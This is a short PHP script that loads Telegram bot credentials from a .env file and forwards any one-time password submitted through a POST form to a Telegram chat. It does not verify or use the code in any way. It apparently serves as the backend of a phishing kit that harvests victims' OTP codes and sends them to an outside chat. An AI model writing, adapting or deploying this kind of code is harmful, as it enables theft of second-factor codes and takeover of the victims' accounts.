<?php
// --- Manual .env loader ---
function loadEnv($path) {
    if (!file_exists($path)) return;
    $lines = file($path, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    foreach ($lines as $line) {
        if (strpos($line, '=') !== false && strpos(trim($line), '#') !== 0) {
            list($key, $value) = explode('=', $line, 2);
            $key = trim($key);
            $value = trim($value);
            putenv(sprintf('%s=%s', $key, $value));
            $_ENV[$key] = $value;
            $_SERVER[$key] = $value;
        }
    }
}
loadEnv(__DIR__ . '/.env');
// ---------------------------------------------

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $otp = $_POST['otp'] ?? '';

    $telegramToken = getenv('TELEGRAM_BOT_TOKEN') ?: $_ENV['TELEGRAM_BOT_TOKEN'] ?? '';
    $telegramChatId = getenv('TELEGRAM_CHAT_ID') ?: $_ENV['TELEGRAM_CHAT_ID'] ?? '';

    if (empty($telegramToken) || empty($telegramChatId)) {
        echo "Error: Telegram credentials missing.";
        exit;
    }

    $message = "New OTP submission:\n";
    $message .= "--------------------\n";
    $message .= "OTP: " . htmlspecialchars($otp) . "\n";

    $telegramApiUrl = "https://api.telegram.org/bot$telegramToken/sendMessage";

    $data = [
        'chat_id' => $telegramChatId,
        'text' => $message
    ];

    $options = [
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type:application/x-www-form-urlencoded\r\n",
            'content' => http_build_query($data)
        ]
    ];

    $context = stream_context_create($options);
    $result = file_get_contents($telegramApiUrl, false, $context);

    if ($result) {
        echo "Success: " . $result;
    } else {
        echo "Error: Unable to send message.";
    }
} else {
    echo "Invalid request method.";
}
?>